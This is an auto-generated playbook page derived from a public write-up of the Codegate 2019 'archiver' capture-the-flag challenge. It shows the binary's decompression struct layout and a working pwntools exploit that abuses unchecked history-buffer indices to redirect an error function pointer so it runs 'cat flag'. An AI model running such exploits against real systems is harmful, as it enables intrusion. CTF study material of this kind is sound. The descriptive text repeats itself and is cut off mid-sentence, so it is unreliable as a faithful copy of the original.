# archiver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AF8328634B331372`
> Repository: pwning/public-writeup
> Original path: codegate2019/archiver/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2019/archiver/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Codegate 2019
**Difficulty:** 

## Description

We are provided with a 64-bit Linux ELF binary and a Python wrapper script. The wrapper reads the input from stdin, writes it to a file, then calls the binary with the file's path. It explicitly closes stdin and redirects stdout to a pipe when calling the binary, which would prevent a trivial shell such as the one gadget addresses. From the name of the challenge, the binary probably implements some sort of compression algorithm. We were not disappointed, and based on previous experience expected there to be a bug involving decompression and a history buffer. The core decompression function is at 0x16D0. It reads a 64-bit magic value and 64-bit decompressed size. Then it reads 1 byte, the top

## Concept

We are provided with a 64-bit Linux ELF binary and a Python wrapper script. The wrapper reads the input from stdin, writes it to a file, then calls the binary with the file's path. It explicitly closes stdin and redirects stdout to a pipe when calling the binary, which would prevent a trivial shell such as the one gadget addresses. From the name of the challenge, the binary probably implements some sort of compression algorithm. We were not disappointed, and based on previous experience expected there to be a bug involving decompression and a history buffer. The core decompression function is at 0x16D0. It reads a 64-bit magic value and 64-bit decompressed size. Then it reads 1 byte, the top

## Objective

Reproduce the documented solution for archiver and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- archiver
- archiver (command 2)

## Tools

python, pwntools, file

## Phases

### analysis: archiver

We are provided with a 64-bit Linux ELF binary and a Python wrapper script. The wrapper reads the input from stdin, writes it to a file, then calls the binary with the file's path. It explicitly closes stdin and redirects stdout to a pipe when calling the binary, which would prevent a trivial shell such as the one gadget addresses. From the name of the challenge, the binary probably implements some sort of compression algorithm. We were not disappointed, and based on previous experience expected

Documented artifact:
00000000 Compress        struc ; (sizeof=0x1B8, align=0x8, mappedto_12)
00000000 vtbl            dq ?                    ; offset
00000008 file_manager    dq ?                    ; offset
00000010 history_buf     dq 48 dup(?)
00000190 outbuf          dq ?                    ; offset
00000198 outbuf_size     dq ?
000001A0 outidx          dq ?
000001A8 uncomp_size     dq ?                   
000001B0 error_func      dq ?                    ; offset
000001B8 Compress        ends

**Expected:** output buffer Zeros: write N 64-bit blocks of zero to output While analyzing these operations, neither copy to history nor copy from history validate that the index into the history buffer.

### analysis: archiver (command 2)

We are provided with a 64-bit Linux ELF binary and a Python wrapper script. The wrapper reads the input from stdin, writes it to a file, then calls the binary with the file's path. It explicitly closes stdin and redirects stdout to a pipe when calling the binary, which would prevent a trivial shell such as the one gadget addresses. From the name of the challenge, the binary probably implements some sort of compression algorithm. We were not disappointed, and based on previous experience expected

```text
#!/usr/bin/env python
from pwn import *

data = ''.join([
    p64(0x393130322394D3C0),
    p64(0x1000000),

    # copy error func to uncomp output size
    p8(0xC0 | 52),
    p8(0x40 | 51), p8(1),

    # increment uncomp output size -> cat flag
    p8(0x80 | 56),

    # copy cat flag to error func
    p8(0xC0 | 51),
    p8(0x40 | 52), p8(1),

    # trigger error func
    p8(0x40), p8(0xff),
])

r = remote('{target_ip}', 4141)
r.send(p32(len(data)) + data)
r.interactive()
```

**Expected:** output buffer Zeros: write N 64-bit blocks of zero to output While analyzing these operations, neither copy to history nor copy from history validate that the index into the history buffer.

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2019/archiver/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2019/archiver/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
